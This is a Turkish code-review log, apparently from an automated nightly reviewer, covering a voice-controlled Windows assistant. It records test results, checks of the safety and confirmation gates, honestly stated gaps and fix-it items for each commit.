- DUR ŞARTI KARARI: "HUD Windows'ta gerçekten çalışır" ve "Ekranı görme ile 'şuna tıkla'" maddeleri gerçek Windows makinesi, gerçek mikrofon/ekran ve gerçek model anahtarı gerektirir; bu ortamda (Linux, Xvfb, sahte nesneler) kanıtlanamaz, her gece bekleyen döngü bunları asla [x] yapamaz. Bu yüzden iki madde "KULLANICI SABAH DENER" olarak işaretlendi ve DUR şartından ÇIKARILDI. Bu, onların kabul edildiği anlamına GELMEZ: yazılı kalıyor, "denenmedi" statüsüyle; sabah kullanıcı denemesinde çıkacak hatalar yeni iş olur. DUR için kalan ölçüt: README (G) kabul + F2 kapanması.
SKYDIVE SEVİYESİ: DUR YAZILMADI (G ve F2 açık).

## 2026-12-21 (gece 7) — Hüküm: KABUL (BACKLOG E: uygulama profilleri), 1 test eksiği

Kanıt: `python3 -m pytest -q` -> **858 passed** (4a82e13, benim çalıştırdığım). safety.py bu committe DEĞİŞMEDİ.
- Kabuk/program yok: `_action` yalnızca `key:` (-> Command key) ve `click:` (-> click_name) üretiyor, diğer her tür None; değer 60 karakter sınırlı; dizin profilleri 20 KB / 50 girdi sınırlı. `test_directory_profile_and_actions_whitelist` bunu doğruluyor.
- Güvenlik hattı: profil komutu `cmds`'a konup router komutlarıyla AYNI akıştan (_step/check/onay) geçiyor; `test_destructive_profile_shortcut_still_asks_confirmation` key:delete'in onay istediğini ve reddedilince çalışmadığını kanıtlıyor. `key:` tehlikeli kombinasyonları (alt+f4, win+r, delete, enter) check() ile onaya düşer.
- Öncelik: profil yalnızca `cmds is None` (router eşleşmedi ya da `suspicious` ile planlayıcıya bırakıldı) ve salt-okuma değilken bakılıyor; router'ın kendi eşleşmesi korunuyor. Yan etki: router'da zaten global "kaydet"=ctrl+s olduğundan profildeki "kaydet" erişilmez (zararsız). Test: eşleşmeyen uygulamada planlayıcıya düşüyor.
- Bozuk dosya: JSON/anahtar/tür hataları ve büyük dosya sessizce atlanıyor (test_broken_and_oversized_files_ignored).
- TEST EKSİĞİ: `click:` profili için riskli ad (Sil/Gönder/Öde) onayı TESTLİ DEĞİL. Kod yolu doğru (click_name -> check -> is_risky_name -> confirm) ama kanıt yok; E2'de 1 test: profil `click:Sil` -> confirm çağrılır, reddedilince tıklama yok.
- Notlar: kullanıcı-yazılabilir profil dizini (yerel) ve sınırlı eylem kümesi nedeniyle risk düşük; gerçek Windows'ta ön plan exe adı denenmedi (DONE yazıyor). Profil tek `exe` adına bağlı, uzantısız/farklı büyük-küçük harf küçük harfe çevriliyor.
SKYDIVE SEVİYESİ: DUR YAZILMADI.

## 2026-12-21 (gece 6) — Hüküm: KABUL (BACKLOG D: hata sınıflandırma, yerel kurtarma, UAC engeli), 3 not

Kanıt: `python3 -m pytest -q` -> **850 passed** (0612e94, benim çalıştırdığım). Commit yalnızca yeni dosya (recovery.py, test_recovery.py) + pipeline.py'ye 22 ekleme; mevcut hiçbir test ve safety.py değişmedi.
- Kurtarmada tıklama yok: `recovery_for` yalnızca `wait 1` ya da `scroll down` döndürüyor, yalnızca click_name/focus_window/list_controls için; `test_recovery_is_harmless_and_never_clicks` ve akış testi (click_name, wait, click_name) bunu kanıtlıyor.
- İzin/diyalog: `BLOCKING` sınıflarında `return "failed"` + "Ben dokunamam" mesajı; ne yeniden plan ne tekrar deneme (test: click_name tam 1 kez, planner 1 çağrı).
- UAC: her adımdan ÖNCE (done hariç) `security_dialog_open(snapshot)`; açıksa hiçbir şey dispatch edilmez (test_uac_window_blocks_every_step).
- Koşullar: kurtarma yalnızca `res.retryable` VE `check(cmd).action == "allow"` VE anahtar (fiil,arg) daha önce kurtarılmamışsa; kurtarma adımları da `_step` (güvenlik/onay) üzerinden gidiyor.
- Adım sınırı: kurtarma adımları MAX_STEPS'i (20) tüketiyor ama her (fiil,arg) için en çok 1 kez (2-3 adım). Pratikte sorun değil; yine de farklı adlarda ardışık başarısızlıkta 20'yi çabuk doldurabilir. Öneri: toplam kurtarma sayısı için sabit üst sınır (örn. 3) ekle (küçük borç, D2).
Notlar: (a) UAC kontrolü yalnızca planlayıcı (`_plan`) yolunda; router tek-adım komutları (ör. "evet", "tıkla") bu engelden geçmiyor, ve ekran durumu bilinmiyorsa (pencere listesi boş) engel çalışmaz (fail-open); gerçek UAC güvenli masaüstünde pencereler zaten görünmez. (b) tespit yalnızca başlıkla, #32770 sınıfı yok; sınıflandırıcı anahtar sözcük tabanlı ("izin", "yetki" gibi parçalar yanlış-pozitif verebilir: yalnızca iş durur, güvenli yön). (c) Windows'ta denenmedi.
SKYDIVE SEVİYESİ: DUR YAZILMADI.

## 2026-12-21 (gece 5) — Hüküm: KABUL (BACKLOG C: adım beklentisi + doğrulama), 2 not

Kanıt: `python3 -m pytest -q` -> **834 passed** (0066869, benim çalıştırdığım).
- Yalnızca zararsız adımlar: `expectation()` sadece launch (bilinen uygulama), focus_window ve http(s) open için beklenti üretiyor; tıklama/yazma/silme/gönderme/pano için None. safety.py bu committe DEĞİŞMEDİ; doğrulama salt okuma (watcher.snapshot).
- Durum bilinmiyorsa atlama: `met()` pencere/sekme listesi boşsa None döner, `_await_expectation` None'u başarısızlık saymıyor (yalnızca `False` sayılır). Test var.
- İki başarısızlıkta duruyor: ilk uyuşmazlıkta "expect" ile bir kez yeniden plan, İKİNCİ uyuşmazlıkta "iki denemeden sonra durdum" + failed. (Ölçüt "en çok 2 yeniden plan" idi; gerçek davranış 1 yeniden plan + dur: daha sıkı, kabul.)
- Riskli adım tekrar denenmiyor: beklenti zaten yalnızca zararsız adımlarda; yeniden planlanan her adım yine normal güvenlik/onay kapısından geçiyor (otomatik tekrar yok).
- Hız: doğrulama yalnızca `_plan` (planlayıcı) yolunda; router tek-adım yolunda hiç yok (diff'te `_await_expectation` yalnızca `_plan` içinde). Beklenti sağlanıyorsa gecikme yok; yalnızca olmayan durumda en çok ~1.6 sn bekler.
- Notlar (blokaj değil): (a) `open` beklentisi alan adının son iki parçasına bakıyor: yönlendirmelerde (youtu.be->youtube.com, kısaltıcılar, co.uk gibi 3 parçalı alan adları) sayfa açılmış olsa bile "görülmedi" deyip 2. denemede işi "failed" bırakabilir (yanlış-negatif). Gerçek Chrome verisiyle denenmedi (DONE de bunu yazıyor). (b) sekme listesi bayatsa aynı risk. D/E sırasında bir `host` eşanlamlı/yönlendirme toleransı düşünülmeli.
SKYDIVE SEVİYESİ: DUR YAZILMADI.

## 2026-12-21 (gece 4) — Hüküm: KABUL (BACKLOG B kısmen: aday puanlama + belirsizlikte tıklamama)

Kanıt: `python3 -m pytest -q` -> **829 passed** (df102b1 + DONE güncellemesi, benim çalıştırdığım).
- Belirsizlikte tıklamıyor: `test_executor_does_not_click_when_ambiguous` ok=False, "birden fazla" + "1)" gözlemi döndürüyor ve sahte backend'de HİÇ "click" çağrısı yok; `retryable=False`. Üç aynı "kaydet" -> ambiguous, aynı noktadaki kopya -> ambiguous sayılmıyor. Kabul ölçütündeki 3 "Kaydet" testi karşılandı.
- Dışlama: devre dışı, ekran dışı ve parola aday puanı 0 (parametreli test). Gerçek backend `CurrentIsPassword` okuyor; okuma hata verirse aday sessizce atlanıyor (güvenli yön).
- Güvenlik kapıları: safety.py ve pipeline.py 34d83d1'den beri DEĞİŞMEDİ; `is_risky_name` (safety.py:49,65), preflight ve "hedef değişti" kontrolü (pipeline 357/380/533) yerinde, ayrıca tek aday yolu eskisi gibi `_go` + doğrulamalı tıklama kullanıyor. Aday adı hâlâ click_name olarak kural denetiminden geçer.
- Dürüstlük: DONE.md satırı Invoke/Toggle, sesli seçim ve Invoke zaman aşımının YAPILMADIĞINI ve Windows'ta denenmediğini açıkça yazıyor. İyi.
- Dikkat (blokaj değil): (a) gerçek `WindowsBackend.resolve` yalnızca sahte backend ile test edildi, pywinauto yolu kanıtsız; (b) `Candidate.offscreen` gerçek backend'de doldurulmuyor (yalnızca `is_visible` süzgeci var), yani "ekran dışı dışlanır" iddiası gerçek yolda eksik kalıyor; (c) belirsizlikte seçim şimdilik planlayıcıya yük ("daha belirgin söyle"), kullanıcıya HUD'da sorulmuyor (B2).
SKYDIVE SEVİYESİ: DUR YAZILMADI.

## 2026-12-21 (gece 3) — Hüküm: KABUL (BACKLOG A: iş sonu özeti; trace/kırpılma maddeleri hariç)

Kanıt: `python3 -m pytest -q` -> **815 passed** (e6d4df5, benim çalıştırdığım).
- Sızıntı: summary.py özeti yalnızca `action_name` ile genel eylem adlarından kurar (`_ACTIONS`, yoksa "işlem"); yazılan metin/adres/pano girmez. Dış metin (not) `secret_reason`'dan geçer, parola/kart varsa boşa düşüp genel cümleye ("Yaptım."/"Yapamadım.") döner. 140 karakter kırpma var.
- Pipeline kuralı: özet yalnızca `message in GENERIC_MESSAGES` (Tamam/Başarısız/boş) VE status ok/failed iken uygulanıyor; açıklayıcı not/cevap (ör. okunan yanıt, Spotify, hata açıklaması) ezilmiyor. `_emit("idle", ...)` artık özetlenmiş metinle çağrılıyor (sıra düzeltilmiş). Doğru.
- 9 testin "Tamam" -> `status == "ok"` değişimi: ZAYIFLATMA DEĞİL, bilinçli ve gerekli. Mesaj artık "Yaptım: …" olduğundan "Tamam" doğrudan kırılırdı; status aynı sonucun daha sağlam (metinden bağımsız) ifadesi, `"Tamam" not in message` -> `status != "ok"` ise eşit ya da daha sıkı. Güvenlik/onay testlerine dokunulmadı. Küçük not: mesajın içeriğini artık yalnızca test_summary kanıtlıyor, pipeline entegrasyonunda "Yaptım" geçtiğini doğrulayan bir test yok (B ile birlikte 1 satırlık test eklenebilir, blokaj değil).
- Hâlâ açık (BACKLOG A'nın diğer iki maddesi): hud-durumlar.png üst kırpılma düzeltmesi ve trace.py'nin bağlanması/iddianın düzeltilmesi bu committe YOK (DONE'da yalnızca özet var). B'nin başına taşındı; B bitmeden de olsa kapatılmalı (REVIEW "gece 2" madde 1-2).
- Ses: özetin sesli okunması bağlanmadı (yalnızca HUD'a gidiyor); README/CHECKLIST'e "sesli" yazılmamalı.
SKYDIVE SEVİYESİ: DUR YAZILMADI (README, Windows'ta gerçek deneme, ekranı görme eksik).

## 2026-12-21 (gece 2) — Hüküm: KABUL (HUD, anlama, kontrol, döngü algılama) + 3 DÜZELT notu

Kapsam: 78f04be..HEAD (028c0ae): web arayüzü, hud.py (varsayılan), test_anlama, trace.py, döngü algılama, tur sınırı, --kontrol.
Kanıt: `python3 -m pytest -q` -> **807 passed** (4.8 sn, benim çalıştırdığım). docs/ui/hud-durumlar.png'yi açıp baktım.

Güvenlik denetimi (hepsi bozulmamış):
- safety.py ve confirm.py 78f04be'den beri DEĞİŞMEDİ. `key ctrl+s` hâlâ onay ister (router'a eklenen "kaydet" kısayolu bu kapıdan geçer); "geri al/yinele/hepsini seç" zararsız tuşlar.
- Dur: Esc ve DUR düğmesi HUD'da bağlı; `_STOP`'a "yeter/hepsini" eklendi ama `is_stop_word` yalnızca TÜM sözcükler durdurma sözcüğüyse tetikler ("hepsini seç" durdurma sayılmaz, test_anlama'da var).
- Onay: HUD'da ONAYLA/REDDET dolu düğmeler, `on_confirm`'a bağlı; görselde onay kartı var.
- Sır: tarama temiz; `kontrol.py` anahtar DEĞERİNİ yazmıyor (yalnızca var/yok; test sahte gsk_/AIza anahtarlarının çıktıda GEÇMEDİĞİNİ doğruluyor).
- Ekran görüntüsü: `vision.py` yalnızca `trains_on_data is False` sağlayıcılara gönderiyor (değişmemiş).
- Web paneli: 127.0.0.1 + rastgele jeton + Host denetimi; varsayılan değil.

DÜZELT notları (blokaj değil, sıradaki işlere girdi):
1. trace.py: `Trace` sınıfı HİÇBİR yerde kullanılmıyor (yalnızca `is_loop` pipeline'a bağlı). DONE.md "iz günlüğü" diyor ama günlük fiilen yazılmıyor: iddia yanlış/eksik. Ayrıca `SENSITIVE_VERBS` içinde `notepad_write`, `type_native`, `search`, `say` var mı bak: `type_native` ve `notepad_write` YOK, yani Trace bağlanırsa yazılan metin 80 karaktere kadar günlüğe sızar. Bağlamadan önce bu fiiller eklenmeli (ya da beyaz liste: yalnızca fiil + uzunluk).
2. docs/ui/hud-durumlar.png: dört durumun logoları görselin ÜST kenarında KIRPILMIŞ (halka/logo yarım). Yapıcı "görsel kanıt" saydı ama ekran görüntüsü pencereyi tam almıyor; ya HUD üstte kırpılıyor ya yakalama yanlış. Düzeltilip yeniden alınmalı. Windows şeffaflığı (-transparentcolor) ve sürükleme HİÇ denenmedi (yapıcı da yazmış).
3. README.md güncellenmemiş: HUD/--kontrol/KUS_UI hiç geçmiyor, "en fazla sekiz tur" yazıyor (artık karmaşıkta 12). Tutarsız belge; CHECKLIST'te README [x] OLAMAZ.
Ayrıca: BACKLOG 6 (iş sonu özeti) yapılmadı; hız/doğruluk için Windows'ta gerçek deneme yok.

Karar: HUD hedefi (Skydive tarzı yüzen logo + cevap) kod ve Xvfb düzeyinde KABUL; gerçek Windows kanıtı olmadan "Skydive seviyesi" denemez. SKYDIVE SEVİYESİ: DUR YAZILMADI (README, iş sonu özeti, kırpılma ve gerçek Windows eksik).

## 2026-12-21 — Hüküm: DÜZELT (arka uç KABUL, arayüz KABUL DEĞİL)

İncelenen: son 8 commit (PC v2 6be86b5 dahil), çalışma ağacı, takipsiz `src/kus_bakisi/ui.py`.
Kanıt: `python3 -m pytest -q` → 744 passed (benim çalıştırdığım). tkinter + xvfb mevcut; ui.py yalnızca `wrap_lines` ile import denendi, pencere hiç açılmadı.

KABUL (PC v2 arka uç, commit 6be86b5):
- Güvenlik kapıları zayıflamamış: `safety.py` bu commitlerde değişmedi; `clipboard_set` hâlâ onay istiyor ve `secret_reason` ile reddediyor; prompt akışı panoya yazmayı `_step` (onay kapısı) üzerinden yapıyor; yapıştırmayı kullanıcıya bırakıyor. "Dur" (`_stop`) araştırma akışında kontrol ediliyor.
- Sır commit edilmemiş: tarama temiz, yalnızca `.env.example` izleniyor.
- Doğrulama (`Planner.verify`) kanıt yoksa EKSİK diyor, tek tur sınırlı (`verified`), testi var.
- `docs/PC_YENILIKLER.md` dürüst: "gerçek PC/Chrome/anahtarla denenmedi" yazıyor. Bu yüzden CHECKLIST'te "gerçekten çalışır" maddeleri [x] OLAMAZ.

DÜZELT (somut maddeler):
1. `ui.py` takipsiz (git'te yok), hiç testi yok, `__main__.py` hâlâ eski `StatusStrip` kullanıyor: yani kullanıcı yeni arayüzü göremez. Bağlanmadan "arayüz bitti" sayılmaz.
2. ui.py'de ONAY yolu yok: `confirm` durumu yalnızca yazı gösteriyor; evet/hayır düğmesi ya da yazıyla "evet" yanıtı `VoiceConfirm`'a ulaşmıyor. Yazı kutusundan gelen "evet" onay mı yoksa yeni komut mu olur belirsiz. Onay akışı bağlanmadan ui güvenli değil.
3. ui.py hataları: kapat (✕) `root.destroy()` yapıyor ama çalışan işi durdurmuyor; `<Double-Button-1>` ölü kod (`if False`); `hint` metni kutuya gerçek metin olarak girip `submit`'te filtreleniyor (kırılgan); `cv.place` + `Entry` üstüne sürükleme yalnızca canvas'ta; `-alpha` dışında şeffaflık/tıklanamaz kaplama yok. `typing`/`answers` büyümesi sınırsız değil ama `answers` listesi hiç kırpılmıyor.
4. Logo "kuşa benziyor mu" kanıtsız: hiçbir ekran görüntüsü alınmadı. xvfb + `import` ile PNG alıp bakmak gerekiyor (yapıcı yapmadı).
5. `Planner.verify` sınıfa dosya sonunda monkey-patch ile ekleniyor (`Planner.verify = _verify`); sınıf içine taşınmalı (okunabilirlik, tip denetimi).
6. DONE.md boş: yapıcı bitirdiklerini yazmıyor; tek kaynak commit mesajları kalıyor.
7. "Dağınık cümleyi anlama" iddiası ölçülmüyor: `tests/test_anlama.py` yok, tek örnek `test_research.py` içinde. Ölçülmeden CHECKLIST'te [x] yok.

Kaynak koda dokunmadım. RESEARCH.md boş (araştırmacı henüz yazmamış), BACKLOG'u mevcut plan + Skydive türü sesli kontrol beklentilerinden kendim böldüm; araştırma gelince yeniden sırala.
